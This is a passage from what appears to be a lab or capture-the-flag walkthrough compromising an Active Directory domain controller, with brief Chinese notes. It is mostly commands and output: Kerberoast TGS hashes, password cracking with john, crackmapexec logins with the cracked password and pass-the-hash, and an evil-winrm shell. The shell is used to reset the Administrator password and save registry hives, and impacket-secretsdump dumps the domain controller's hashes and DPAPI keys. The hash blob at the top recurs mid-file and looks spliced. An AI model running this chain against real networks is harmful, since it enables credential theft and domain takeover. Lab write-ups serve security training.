fb6c125b9ddb24126062165b0b3df2ad4c16d2643ef9074095e3bc0a96d9b0c5141b05604d1ecaae3537128b8f13860ef5e6383942214f0c7eecc8d46c9ff37a1d415893e56edadcb57881cbaf8b1ecffe01faf66a41ed98aef82676b796f66838f336d3f2918d0ee00d54d9440470648f09faeec170f42640ecf3a3c3be2d5ed08664046c6ea0a890192bb881f61c70c0f8b21477e55afb9b526f509edfcf0fe831fd1acc8485d74de419e0dd7d64b233eb39e9ad02e1b67805bcd8f4bf0985e8c474a581ae13456eb1509a9100d6e13a8e34a095596ca087ef58ec2e236f5bc9c862b6b5e364ff3ccc6d34a9ec729ab2c2dc13eeb2cddc4bf79b13f6906357b122d97cc8f94de4d9ad168863e4242f786611459b9a110d6f85f119c2495a8301aec2a2b627930e9fd6da68611343ea85eccb8f5801aa
$krb5tgs$23$*firewall_svc$SOUPEDECODE.LOCAL$SOUPEDECODE.LOCAL/firewall_svc*$32124c4e4bf7daa99b78dbce49b58dca$89dc814e3e86a13216eaa84942100f49495c13d96c798bdb039f5767fda51bc45a074514a5809a6c3e24ddff47f4d3cb11f2d25ad918c6dab6345c4b01db69e778512d71193a957c1132cd5d38331c575d9f94e2ea949ff70fa6eac52cb73983c4f9ac965068874d941e8f6f85d083f415709bda78bf1f95d7b42dfb80ae9dd412a568d17ac5cbd87c3c63232ceb75baff23bb4df33b1044a72dddd8843cb6c158122e7de9ebe8bd2aea00a80b8817f5796345982d7308229d62c9804733e32856713d4529325ec08d0bc32056e60d71ab173c867c111c3616b3491970585954335c6dcc7fba25e1e6876996cf8c140eadf1797dc607188cc557951f9a1534d7e3ca6a00c8dfdc70c7abf0b96c62f7464676c09b28f91754d93bc9421a59fcf8c1bee04928d0582707b4ca4d6a3f162fe908d636db408ad723b745d333c975df7d2955afa9417b98d975e0320b1cda1f9c5a707f2079b19b278eebc081b4a9e6352021c3df65152aba4b99f61335b16f35fc3338c2f87b6c6a4bd40d45c9b9e3687f4eed022a889c8440cfadb6e5b5d4bede7f566543c2706f3ace69f68e25d7b596d8a1cc7a550afd5898ef9252e3da5804cf1b05505d28fcc12bcbfa8c8e20d39a0efe7b7c38bf080bad8674e7f23823f167dd2d4468cfe774bc80de390455aa5bae2fd722109ab3e57fb17c07fd038198c21d3a7863ee06ca31f8aef61b3acf8bfec43715b62b9b75329cd47dd53ca3ae457ed6ddb070cb105de940e83188bdfbcdc45207acda1556aadd0570e4cd3250fd53b114418b11c40746b4d10394e87bd7324ba30f13e86d6afaf2bbeb84b88b0852f45dd9a9f9f853c706b37a38ef68573d244ce138b5c96ceb615a833366ce88061404f4bf73eadbf119aa25d491b4bf259cfb12cb503a7735a4f80bc50f2303f2ced3ecdf90d7bd861e0dc323e5f8856c794cda800372d8acd498b86e600882d801483fe9b5ebdbecec744c066e5ef5e25f347817ed165797c862a868d55d0512b8ec402dec64d68c405324c0d0066bf60ca65eb782c82d1fda202895026142aa495d4ce61a0520d42d9582669ea5a82e5217925ac08771e052f18f7cfd5353eddc01920fcacd5bfc14ece608a58ccd73536a1795149e932fef42cee6ab5da8f43b357414efb310d21132c6622d5116c08cfa403195051585a0c6cea35b31c8b5bd8c38f06bcfefd14ae12ec95b740dc9b5ec9d336d02e3824839d04794fb2e3504cab84ba1750922cab896f0b03ac91ba2815b2099a3c82166a795ab4ebba46e2059f96c62d63ec8e2341ce08a05aa56c137f5b2122e2deb10439a3210ca335a57b8f44758096b799c087483eb51389e12f7cbb05687586a6e05a7d3712585f17e0cd88870752cfdb28b5cb76f0f72b9e15fa8795152e0c5c05323c204eb379c361b15146e4947ad841fa234cf8c700b26e9e82eddb45cdfde76fe8db24d454fe814d3693581b95e61935d9810
$krb5tgs$23$*backup_svc$SOUPEDECODE.LOCAL$SOUPEDECODE.LOCAL/backup_svc*$2f6bcadb2ff7b190d27b3e1aa5106c6f$047c4ef16cf5c55835bb494779de65d7fc6d3f8b471a7ce06173fcf1d1c31d54f5a6541f7df1ff08d24298ac363b9ccd3ceab630da815be7b6ff78a4cc2e4a45e2e0ab45cbc5f83210c4c58159c1334508f059fb515942234118eeb6fa58071d5384a0fc4fff2578b890cdf471494baa35937f1c5f55585cf719442ce56b6b1d077bfbdfe6e51a07259770bc511035f8e6f6916466a29924983879ec011824446bdec0c62696bcc013687a6fe4c7ff42428facd378ffd8f9f62571568ff4ab111fbd32caa48d0058069ac9e54bfbfe64a404b7643a3476bfa2923fc8039f204220d07e4ffc79de0f1be87a000a29237fe5f91add8029d958f3a1b74693968732c13717cb01ec513064a670421e0a4812a50396804c1dd47ff13746f8ef2aec0cd634a8e274c0d3e0567f2c59b850de8e5fe21637742a2b6c06914c2eefa06201ef6edbe953b7ffa11b35d1034cc010065af69a299e81e7f1a593546e8198c3928bb505a25717ca054761f6dbb90b2be44e0506d10237e8453e95d8bd3342cb5b9cb9a3e9450b91610be00ffbac97df6cf0ca9317c60ca19fe17e3af50e30addd75c7cc256aad778cc16b64eab0cb09441b18d1eb805f58983c31016bb6680ade956834df4e339a19639284fb30cc58746955f2552030532fe78a83d532df1833e342d05e97ef4c03d264d0377ecc1bc05e643afb3ac34785be50461d898f6a81c983033eefed82abed4d714cfed43f14c0397b3add1d5f66e77707debbd85744b75d323fef06df44ad3c2edf39a78bed65e10f105a3a99d5ab580be39bc8c4c82ec77e160920a8ae20341bc6f0d5195fe21bdd003345eaf3277b7cda9d21d2d9698a1cbfda257f68890fe3801374541d9a16c9c8bc370b9a181fb9101645043bc4b290c79e3b1831cf1474683b6821bac88b2fbc90771a0bc2531b71501acba31239c8142a8c08258b834a65d247199ed521ac9725979d73580215648497bf2fed7a25bd27ff1058616cb99b35d2ba3d1c32ca64a27adbc1d037227fba33622ad6e3c7c38ee1b7704df0b861629fcc310a238d529b3f3822619587c57a99ffcb9837764c21b8eb6a051205ca28236c213d4be84b1f0d466b83147afe3878837c4c9fd5f9cf1b446b4481595baca5d8d586a43910fa3acb23ba2d3134cc1bfd4771ed82d3f041c8e32f7154b5352abe520dd4a922801118d3cde580f6ecadc864e78363993304624ddcb6dbd302468d2c05181fb2d16b9a693f33b0d12104b5b0a41d609044ea45ec80483c5ee9396a04735eef3c92ad2cfe69259449bb65815b28b001efbe817f91a8c50e3c7ba2db31683c36154a9f327d622df8fd958603029fd00957b842bfa120f2203ba847eb618862963536e1eda27aca7676b95d6133cef727a3d907c255041b32875f7f93a7a6b6926097c57da879d89fb3c2dab441ecca278c8118357ecd2e2edb14355a599ed953dfb061e9075130bd8a6b2d09931d
$krb5tgs$23$*web_svc$SOUPEDECODE.LOCAL$SOUPEDECODE.LOCAL/web_svc*$ba0aa3aa785351e2890327c537324f4a$e69b1394038b01029e3f1381d7c6db7c0c32882747ff187df94313eba1017b7631eb2a5ee3bdc9dc2036e44276d9a059e5d976ca018f81d7ab7fb9bb509f756071fca55eb6fd875339b0fd7d8a43292e1c2600d383d41a81544f0ad7442c9bfe1c302b8fa33f2a8da484715189028e0ea98fac4fd5673d82d7e618f36bd751fcc3f4ade21dcb3e0abb68c6747b8d53d326715ac41a5ea117e1dba562b88fce49f17d09e694d5846d2f76b39b1ab5cab3d40dc24e33c73fc685551e70821b71820dec39560de33c00688dbb16862c2b2189a606fabf2d877ab5e8abced832d450f13581fa4d278f71692d193b967aa18394d4bea9d4064a177c7cc33e099bc4dbf1d4f7b39a78986fac036dad92be77d7e90d875a13d3f1d528af8a1eae85c6d895039352d78e4ffaba98b2acac8dbfa7b4174740a8314af9f39b840cb84d205fc2031b3560f967e923b9d2b74b010d586f2770de5df46a1fa2eb1d9465ee08693060347abd6461130fe69469e877e12373efbaf30f3d9cc5f1f6e058396833f3882239eceb36985c7c5d39e5aaddcc61090aa85890f10c03e3feb0de494c5ebc4df23d9c9d19c4d665c74ebfcf065c07fee3282b330cdca5c56e8463f07a047e2320de8a80c12943952481456d6289796142741b1a37fdff79cde57262e0f46a723aca5ffbd30cc275b7cb8563bff0d6c9dc6e74ba6ff339c615eccc4260066de8165bb2c913e7b83a60bcd883a79eb6b119b16fe966f0a37814a058286b3aeaef005826d74f0ae851f7661f941953ea912d65d80e385ae328e60393471a50e29e371cac7731f479ecbd77b8c9b86207d50c6dcc763906bd05aeb1323f1d5080f86e66108860705ff8cf9c9eedeb01e0517cfca97b251786df73830acd0eb1498b0494d49a2e61051244bc413c896638ff7a0d5b0d52b388742bb5ecbfced3e2978c308f6c3492594c62aef2c027f2c40517ecbe5a35eadac8ec8904a92c34ac457bcc575ba5f4a9b1ac88624224a33b7e52505cefc239ba7c94ae04118bc97092126f65be32bcf1f8d1e1e956b8dbb4175d76dae14311ee0c097702ea287136da9f9578e5f41f7176da341e1a2f604bd85b5cb29a6683fb499091bc002953bf7965da88219221ff27f075d779804118b3dd7ff55db68ed9f3172cde4fd60d825f6cd63e5421eea6e4ae40d8dc24a68623f2c8144ef5f850794446e439fbc5ea93974b8725221169d7c3d137d500abb083c958386022257b472ffead1dcc105726d36b70caa6b9936555184a0c9d367b0215133150b84baaa079784a5296d62a43c15d808129d356cfb4a503c0f5633ac0daf77e219e14ee2ef5072d1266a589cede4b793c70ae49e2170e00b56be8bf3e6977a83aa75398a5ccbfb83026301ef9b08c20d95ea06537a7d9b12012908169c1cb4ec4b87f519bcced38b0cea49cdb93630b2a680e98ede717fc8c756ed363f12caf007710c7925f11a810b664ddef
$krb5tgs$23$*monitoring_svc$SOUPEDECODE.LOCAL$SOUPEDECODE.LOCAL/monitoring_svc*$7af9d4d8ae44d27a2fbf0385fbd03830$1fbc7f13835607f2eedb9f7e5b7d11b0ac00007cde6bd91f0baefaeaa334bbb56b2ab44c48b0c80f0b0452081edc18cad52f3c39ed0f7ed22f0d8448f51890aa3eb7e099973a9d9abe013f3e653e7a927a6b36ae0159501908ad110e946368147d56a4726c5cef97bb9ec7a77b2e2784e7a3a53316ecd2438e6ee7a50b8d39eefe3ba67f08529d99fe214934b5469277be4fe7ae9d4dfbae42566cd6b622ab7b7d5e747bcc3593eb7a1ad2c9511fcec24ad3a4f5e2fc5397470e2d965aa74d06d55eba0fc128fbd824dfb76d1c396b8e5e1e3657464949e05cf4744669591dea220aa3560431cd0e875cfd18c313ee217337cff9745664c5b11a6bf710308227130eaa3f938f277e2f60e222e963ce6ef993d5d2fb9dfb056b4ff7e16be24c957e33531b7b9fb40df834070c3cc58b84f7ac53bd090ffb38bf7ef83797934c235043835f6f45d0727d35c1dd2be1c9ee0dac0e37d3043f0cfb62e9ff9bdc7407efbcd6914e07ba0af23945705105dbc751aa97c5aa3df3ed913326166d324e180c52988cfbf4a67d85834696c7e427c94a0eab2d637bcd1504da0482a842321f0b2e7ba019a88cc35a11f6b781ae8c5bc95241a4f3f1bdad0e104d03a5fce590c7b9cd16542108fb3da3a6bebbfcb33537f838b8c4bdb4e51809ac4780176a64ddeb3c951f37e1b5f0f0c5dc8b011ad27fd9e0738a42c30a793d87a0dba6a2d874b437c4548cad8810873f5303153a96f0cbf97016017c4c8e624e1e5ea72826f857d88149021b4c60979ae0c454bc6e7524ce55bdbde80a4dcfc53d0cdffd6e6b836c6307583ad5f711b8dffc43885530eb85a2d324b1f9b7051bc6c15012002a77f966b647063bd29094d1159177e6b7d2c9473aa847066a516d5431e22e6e3fe8fbbbda6f5acada622a0e4440ba6dfe473d3f2948c0ea575c119a8346af4afa40c0c2be273d3fed87a612d2ce13120fcc74c20a7aba6d85ec0c60089edcda67eff43fcfafdb7f5a8bf47cd1b9cede3c7e43a4acf4bba9a77ce66c3ad188c49c1acee6fa4f9c6fff783db2bb07cafb4bcd803a05e7997f2fae45d74a7fdfbb5479665f59b83cb2118825c862d37f53ea01d1108affeb26858cfd75eeb4ee36067d562d2ec64ac814095750adf1d8e8c350465e39b16847c83afe301a68153879b2a654c6a5747b04f6b85e8ae071a25449b9f278cdd7c5d14fff0f38b07a21d83fcf64941fbdb4245972baee755ecb1b7f39dc0b7057f42a258a8120012e90a56cefffc11642aedf4129fb2d1fb40374c5785c26889100136aefafbce4ce6dde4108717d29b2e216885ec17a187ac535471acd451a1c866304f462da1df4a3ce45aa01f1361a26eb2763aefb83af7af0b87ba46f8793c2f8e0dc96c85846c76f69e69c38b067e7762669d0e0bd09d01bb63d21721817ddf0e5460f6e829a578b215d23e51709debb4288dcbce4d37804feb90983d2dd3fb4bd021120aa347af4

$ cat fileserver_tgs.hash
$krb5tgs$23$*file_svc$SOUPEDECODE.LOCAL$SOUPEDECODE.LOCAL/file_svc*$07882084e59fd9c44901d4d402a16434$1038b42aa6b9e63997956ebd1b599378416d1ed53b5f9970891382eca3bc4533ba543c4812a908bc610869307f174fabf53ec6a7650b9976acf6578fe47b661b10a4aed7922d44ebc49388380785347a315263eb93a4d14c0ae7af52552071ffa436bf0107e458cda35e9e9da47f64d4b818a5d11e89ff1b0e1a1a42d68833bc30082cb1ced9f30d854d51a82fb1946b7c585fbcb9591cbbc8052cb1b7cc38926611d227ac2af2db042baba8ad5f95bea44a04817a5c5574145c5950b2dba9b265adc9a4fb555903ea22fdc7a069abad2fb72c58f92fbd1062ddfbbe1857f960325a0513b91ace91edb01e8cbb471d94fa462e32e349eeea060d72fd2e4842f26dd1614efff82e04b605ed881a2cdb1b7506e4058fe5a2b57ad2928020cbd3312054683d111857ef35eebcd4d81ec14ba6f1271f2b15df55f1dc617b68eaf94f6271c2b70bd53a9783af02895d6b097f55dd75295cc635d1f372d74210c3e12b7b10938ae521af687ed4e9adaaa77fb283b4467870554a7bf1c9df4edc9c03c7dd6d1452613e8aa7fd2c429ae34c9c23c9cf8719f2ef6f200a28cb3eb6d91843a3c4aff36a52692963d564507949a506be585ee0404034c625b25ad4d7c6e977028b7baf87ce6c9f9f58e89a208226f4cfd294f0c29652f6015e9f5bea80924b1b1887c023afd23621f394e8b4a904d509f07eb8a7922b17b2cdd69401a2abb91b2cfa3fdd23f3cac3746cd607897b965612d8ec05676c472f3f797e8966cdb43b9a3e744bc4455c77cce1adc7c09acb9a83972f9d1861a4dce908bc56aca65480d23d48596c118b1389cd14108c7306a3f07f099cd469a737d608bf600756f02abbb02e8ecdd45e5061eaa92ba47102c9ff3955a38a553593c11bd789f5efaf5a4cc24f96a083c4b1bc30763a42376274fe9b604c0b6c8859e838d0277b9b8a3570148b841d348a04f8e008f0f93f080d9c1c15902c3b54b30426dffb4bcc3003c2ccc84080f3334b0989e89432551ddd8fd0e9c748742ecf921e99e65bfa54dc97ceecfca02aa4cef1fb6c125b9ddb24126062165b0b3df2ad4c16d2643ef9074095e3bc0a96d9b0c5141b05604d1ecaae3537128b8f13860ef5e6383942214f0c7eecc8d46c9ff37a1d415893e56edadcb57881cbaf8b1ecffe01faf66a41ed98aef82676b796f66838f336d3f2918d0ee00d54d9440470648f09faeec170f42640ecf3a3c3be2d5ed08664046c6ea0a890192bb881f61c70c0f8b21477e55afb9b526f509edfcf0fe831fd1acc8485d74de419e0dd7d64b233eb39e9ad02e1b67805bcd8f4bf0985e8c474a581ae13456eb1509a9100d6e13a8e34a095596ca087ef58ec2e236f5bc9c862b6b5e364ff3ccc6d34a9ec729ab2c2dc13eeb2cddc4bf79b13f6906357b122d97cc8f94de4d9ad168863e4242f786611459b9a110d6f85f119c2495a8301aec2a2b627930e9fd6da68611343ea85eccb8f5801aa

$ john --wordlist=/usr/share/wordlists/rockyou.txt fileserver_tgs.hash
Using default input encoding: UTF-8
Loaded 1 password hash (krb5tgs, Kerberos 5 TGS etype 23 [MD4 HMAC-MD5 RC4])
Will run 8 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
Password123!!    (?)
1g 0:00:00:02 DONE (2024-11-27 09:33) 0.4629g/s 4969Kp/s 4969Kc/s 4969KC/s Passwordas..Pamiilaq
Use the "--show" option to display all of the cracked passwords reliably
Session completed.

$ crackmapexec smb 192.168.31.40 -u 'file_svc' -p 'Password123!!' --shares
SMB         192.168.31.40   445    DC01             [*] Windows 10.0 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False)
SMB         192.168.31.40   445    DC01             [+] SOUPEDECODE.LOCAL\file_svc:Password123!!
SMB         192.168.31.40   445    DC01             [+] Enumerated shares
SMB         192.168.31.40   445    DC01             Share           Permissions     Remark
SMB         192.168.31.40   445    DC01             -----           -----------     ------
SMB         192.168.31.40   445    DC01             ADMIN$                          Remote Admin
SMB         192.168.31.40   445    DC01             backup          READ
SMB         192.168.31.40   445    DC01             C$                              Default share
SMB         192.168.31.40   445    DC01             IPC$            READ            Remote IPC
SMB         192.168.31.40   445    DC01             NETLOGON        READ            Logon server share
SMB         192.168.31.40   445    DC01             SYSVOL          READ            Logon server share
SMB         192.168.31.40   445    DC01             Users

$ smbclient -U 'file_svc' --password 'Password123!!' //192.168.31.40/backup
Try "help" to get a list of possible commands.
smb: \> dir
  .                                   D        0  Mon Jun 17 13:41:17 2024
  ..                                 DR        0  Mon Jun 17 13:44:56 2024
  backup_extract.txt                  A      892  Mon Jun 17 04:41:05 2024

                12942591 blocks of size 4096. 10901039 blocks available
smb: \> get backup_extract.txt
getting file \backup_extract.txt of size 892 as backup_extract.txt (51.2 KiloBytes/sec) (average 51.2 KiloBytes/sec)

$ cat backup_extract.txt
WebServer$:2119:aad3b435b51404eeaad3b435b51404ee:c47b45f5d4df5a494bd19f13e14f7902:::
DatabaseServer$:2120:aad3b435b51404eeaad3b435b51404ee:406b424c7b483a42458bf6f545c936f7:::
CitrixServer$:2122:aad3b435b51404eeaad3b435b51404ee:48fc7eca9af236d7849273990f6c5117:::
FileServer$:2065:aad3b435b51404eeaad3b435b51404ee:e41da7e79a4c76dbd9cf79d1cb325559:::
MailServer$:2124:aad3b435b51404eeaad3b435b51404ee:46a4655f18def136b3bfab7b0b4e70e3:::
BackupServer$:2125:aad3b435b51404eeaad3b435b51404ee:46a4655f18def136b3bfab7b0b4e70e3:::
ApplicationServer$:2126:aad3b435b51404eeaad3b435b51404ee:8cd90ac6cba6dde9d8038b068c17e9f5:::
PrintServer$:2127:aad3b435b51404eeaad3b435b51404ee:b8a38c432ac59ed00b2a373f4f050d28:::
ProxyServer$:2128:aad3b435b51404eeaad3b435b51404ee:4e3f0bb3e5b6e3e662611b1a87988881:::
MonitoringServer$:2129:aad3b435b51404eeaad3b435b51404ee:48fc7eca9af236d7849273990f6c5117:::

$ crackmapexec smb 192.168.31.40 -u 'FileServer$' -H 'aad3b435b51404eeaad3b435b51404ee:e41da7e79a4c76dbd9cf79d1cb325559' --shares
SMB         192.168.31.40   445    DC01             [*] Windows 10.0 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False)
SMB         192.168.31.40   445    DC01             [+] SOUPEDECODE.LOCAL\FileServer$:e41da7e79a4c76dbd9cf79d1cb325559 (Pwn3d!)
SMB         192.168.31.40   445    DC01             [+] Enumerated shares
SMB         192.168.31.40   445    DC01             Share           Permissions     Remark
SMB         192.168.31.40   445    DC01             -----           -----------     ------
SMB         192.168.31.40   445    DC01             ADMIN$          READ,WRITE      Remote Admin
SMB         192.168.31.40   445    DC01             backup
SMB         192.168.31.40   445    DC01             C$              READ,WRITE      Default share
SMB         192.168.31.40   445    DC01             IPC$            READ            Remote IPC
SMB         192.168.31.40   445    DC01             NETLOGON        READ,WRITE      Logon server share
SMB         192.168.31.40   445    DC01             SYSVOL          READ            Logon server share
SMB         192.168.31.40   445    DC01             Users

$ crackmapexec smb 192.168.31.40 -u 'FileServer$' -H 'aad3b435b51404eeaad3b435b51404ee:e41da7e79a4c76dbd9cf79d1cb325559' -x "whoami"
SMB         192.168.31.40   445    DC01             [*] Windows 10.0 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False)
SMB         192.168.31.40   445    DC01             [+] SOUPEDECODE.LOCAL\FileServer$:e41da7e79a4c76dbd9cf79d1cb325559 (Pwn3d!)
SMB         192.168.31.40   445    DC01             [+] Executed command
SMB         192.168.31.40   445    DC01             soupedecode\fileserver$

$ crackmapexec smb 192.168.31.40 -u 'FileServer$' -H 'aad3b435b51404eeaad3b435b51404ee:e41da7e79a4c76dbd9cf79d1cb325559' -X 'powershell -Command "Get-ADComputer -Identity ''FileServer$'' -Properties *"'
SMB         192.168.31.40   445    DC01             [*] Windows 10.0 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False)
SMB         192.168.31.40   445    DC01             [+] SOUPEDECODE.LOCAL\FileServer$:e41da7e79a4c76dbd9cf79d1cb325559 (Pwn3d!)
SMB         192.168.31.40   445    DC01             [+] Executed command
SMB         192.168.31.40   445    DC01             INvOke-EXpREsSion : At line:1 char:1
SMB         192.168.31.40   445    DC01             + [Net.ServicePointManager]::ServerCertificateValidationCallback = {$tr ...
SMB         192.168.31.40   445    DC01             + ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
SMB         192.168.31.40   445    DC01             This script contains malicious content and has been blocked by your antivirus software.
SMB         192.168.31.40   445    DC01             At line:1 char:2
SMB         192.168.31.40   445    DC01             +  INvOke-EXpREsSion( (( 91 , 78, 101 , 116 , 46 ,83,101,114, 118,105 , ...
SMB         192.168.31.40   445    DC01             +  ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
SMB         192.168.31.40   445    DC01             + CategoryInfo          : ParserError: (:) [Invoke-Expression], ParseException
SMB         192.168.31.40   445    DC01             + FullyQualifiedErrorId : ScriptContainedMaliciousContent,Microsoft.PowerShell.Commands.InvokeExpressionCommand

$ evil-winrm -i 192.168.31.40 -u 'FileServer$' -H 'e41da7e79a4c76dbd9cf79d1cb325559'

Evil-WinRM shell v3.7

Warning: Remote path completions is disabled due to ruby limitation: quoting_detection_proc() function is unimplemented on this machine

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\FileServer$\Documents> whoami
soupedecode\fileserver$

*Evil-WinRM* PS C:\Users\FileServer$\Documents> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                            Description                                                        State
========================================= ================================================================== =======
SeIncreaseQuotaPrivilege                  Adjust memory quotas for a process                                 Enabled
SeMachineAccountPrivilege                 Add workstations to domain                                         Enabled
SeSecurityPrivilege                       Manage auditing and security log                                   Enabled
SeTakeOwnershipPrivilege                  Take ownership of files or other objects                           Enabled
SeLoadDriverPrivilege                     Load and unload device drivers                                     Enabled
SeSystemProfilePrivilege                  Profile system performance                                         Enabled
SeSystemtimePrivilege                     Change the system time                                             Enabled
SeProfileSingleProcessPrivilege           Profile single process                                             Enabled
SeIncreaseBasePriorityPrivilege           Increase scheduling priority                                       Enabled
SeCreatePagefilePrivilege                 Create a pagefile                                                  Enabled
SeBackupPrivilege                         Back up files and directories                                      Enabled
SeRestorePrivilege                        Restore files and directories                                      Enabled
SeShutdownPrivilege                       Shut down the system                                               Enabled
SeDebugPrivilege                          Debug programs                                                     Enabled
SeSystemEnvironmentPrivilege              Modify firmware environment values                                 Enabled
SeChangeNotifyPrivilege                   Bypass traverse checking                                           Enabled
SeRemoteShutdownPrivilege                 Force shutdown from a remote system                                Enabled
SeUndockPrivilege                         Remove computer from docking station                               Enabled
SeEnableDelegationPrivilege               Enable computer and user accounts to be trusted for delegation     Enabled
SeManageVolumePrivilege                   Perform volume maintenance tasks                                   Enabled
SeImpersonatePrivilege                    Impersonate a client after authentication                          Enabled
SeCreateGlobalPrivilege                   Create global objects                                              Enabled
SeIncreaseWorkingSetPrivilege             Increase a process working set                                     Enabled
SeTimeZonePrivilege                       Change the time zone                                               Enabled
SeCreateSymbolicLinkPrivilege             Create symbolic links                                              Enabled
SeDelegateSessionUserImpersonatePrivilege Obtain an impersonation token for another user in the same session Enabled

*Evil-WinRM* PS C:\Users\FileServer$\Documents> whoami /groups

GROUP INFORMATION
-----------------

Group Name                                         Type             SID                                         Attributes
================================================== ================ =========================================== ===============================================================
SOUPEDECODE\Domain Computers                       Group            S-1-5-21-2986980474-46765180-2505414164-515 Mandatory group, Enabled by default, Enabled group
Everyone                                           Well-known group S-1-1-0                                     Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access         Alias            S-1-5-32-554                                Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                                      Alias            S-1-5-32-545                                Mandatory group, Enabled by default, Enabled group
BUILTIN\Administrators                             Alias            S-1-5-32-544                                Mandatory group, Enabled by default, Enabled group, Group owner
NT AUTHORITY\NETWORK                               Well-known group S-1-5-2                                     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users                   Well-known group S-1-5-11                                    Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization                     Well-known group S-1-5-15                                    Mandatory group, Enabled by default, Enabled group
SOUPEDECODE\Enterprise Admins                      Group            S-1-5-21-2986980474-46765180-2505414164-519 Mandatory group, Enabled by default, Enabled group
SOUPEDECODE\Denied RODC Password Replication Group Alias            S-1-5-21-2986980474-46765180-2505414164-572 Mandatory group, Enabled by default, Enabled group, Local Group
NT AUTHORITY\NTLM Authentication                   Well-known group S-1-5-64-10                                 Mandatory group, Enabled by default, Enabled group
Mandatory Label\High Mandatory Level               Label            S-1-16-12288

*Evil-WinRM* PS C:\Users\FileServer$\Documents> hostname
DC01
*Evil-WinRM* PS C:\Users\FileServer$\Documents> net user Administrator H4ck3d!
The command completed successfully.

*Evil-WinRM* PS C:\Users\FileServer$\Documents> reg save HKLM\sam sam
*Evil-WinRM* PS C:\Users\FileServer$\Documents> reg save HKLM\system system
*Evil-WinRM* PS C:\Users\FileServer$\Documents> reg save HKLM\security security
```

下载可以使用crackapexec 和 smbclient get 进行下载

```text
https://blog.csdn.net/qq_42077227/article/details/130279040
```

crackmapexec smb 172.16.251.152 -u user -p pass --put-file /tmp/whoami.txt \\Windows\\Temp\\whoami.txt   上传文件

crackmapexec smb 172.16.251.152 -u user -p pass --get-file  \\Windows\\Temp\\whoami.txt /tmp/whoami.txt    下载文件

```text
\\Users\\FileServer$\\Documents

$ crackmapexec smb 192.168.31.40 -u 'FileServer$' -H 'aad3b435b51404eeaad3b435b51404ee:e41da7e79a4c76dbd9cf79d1cb325559' --get-file \\Users\\FileServer$\\Documents\\sam sam
$ crackmapexec smb 192.168.31.40 -u 'FileServer$' -H 'aad3b435b51404eeaad3b435b51404ee:e41da7e79a4c76dbd9cf79d1cb325559' --get-file \\Users\\FileServer$\\Documents\\security security
$ crackmapexec smb 192.168.31.40 -u 'FileServer$' -H 'aad3b435b51404eeaad3b435b51404ee:e41da7e79a4c76dbd9cf79d1cb325559' --get-file \\Users\\FileServer$\\Documents\\system system

$ impacket-secretsdump 'SOUPEDECODE.LOCAL/FileServer$@192.168.31.40' -hashes 'aad3b435b51404eeaad3b435b51404ee:e41da7e79a4c76dbd9cf79d1cb325559'
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

[*] Service RemoteRegistry is in stopped state
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0x0c7ad5e1334e081c4dfecd5d77cc2fc6
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:209c6174da490caeb422f3fa5a7ae634:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
[-] SAM hashes extraction for user WDAGUtilityAccount failed. The account doesn't have hash information.
[*] Dumping cached domain logon information (domain/username:hash)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC
SOUPEDECODE\DC01$:aes256-cts-hmac-sha1-96:338cfc377a00e27e8a34dcbb05f21127eeae3055f616b93a2ad0610b7fde8e41
SOUPEDECODE\DC01$:aes128-cts-hmac-sha1-96:31b9e741da112d83ab63f385cd4c7964
SOUPEDECODE\DC01$:des-cbc-md5:ae0875e3aec10480
SOUPEDECODE\DC01$:plain_password_hex:454b8464078b0f0ed9e84cfbd9aa74ced0e207aa7c64e454c5dde48bdc3ce4d441b2e55b36c28be903b19fbfc29b255bc0d472e92e4229dac3a9451d92b506d06a425946417e09849cd68b65d5558b03cceffbb64937a9ccfe89683cf707bbe48d7866795a4b5f7e8b2e1f4edf497c2bf31184d4e7db9f1534be7dab873d5863bada5d00c24d7badf445cf3584ce65b5aad6818071cd102f5e460e377d70dd15e4ceb9a2c3397a357c5fea0d0518a05b86afabb81dfbdc94ec052087a92fa9305751fda366f97087a03d5dd002c57c686aa9b5bac5c46c21152ba0df16488b6477f3b71c8f6ef358787fbdad084ed12b
SOUPEDECODE\DC01$:aad3b435b51404eeaad3b435b51404ee:ca925c0ded53120f49850aaafe347209:::
[*] DPAPI_SYSTEM
dpapi_machinekey:0x829d1c0e3b8fdffdc9c86535eac96158d8841cf4
dpapi_userkey:0x4813ee82e68a3bf9fec7813e867b42628ccd9503
[*] NL$KM
 0000   44 C5 ED CE F5 0E BF 0C  15 63 8B 8D 2F A3 06 8F   D........c../...
 0010   62 4D CA D9 55 20 44 41  75 55 3E 85 82 06 21 14   bM..U DAuU>...!.
 0020   8E FA A1 77 0A 9C 0D A4  9A 96 44 7C FC 89 63 91   ...w......D|..c.
 0030   69 02 53 95 1F ED 0E 77  B5 24 17 BE 6E 80 A9 91   i.S....w.$..n...
NL$KM:44c5edcef50ebf0c15638b8d2fa3068f624dcad95520444175553e85820621148efaa1770a9c0da49a96447cfc896391690253951fed0e77b52417be6e80a991
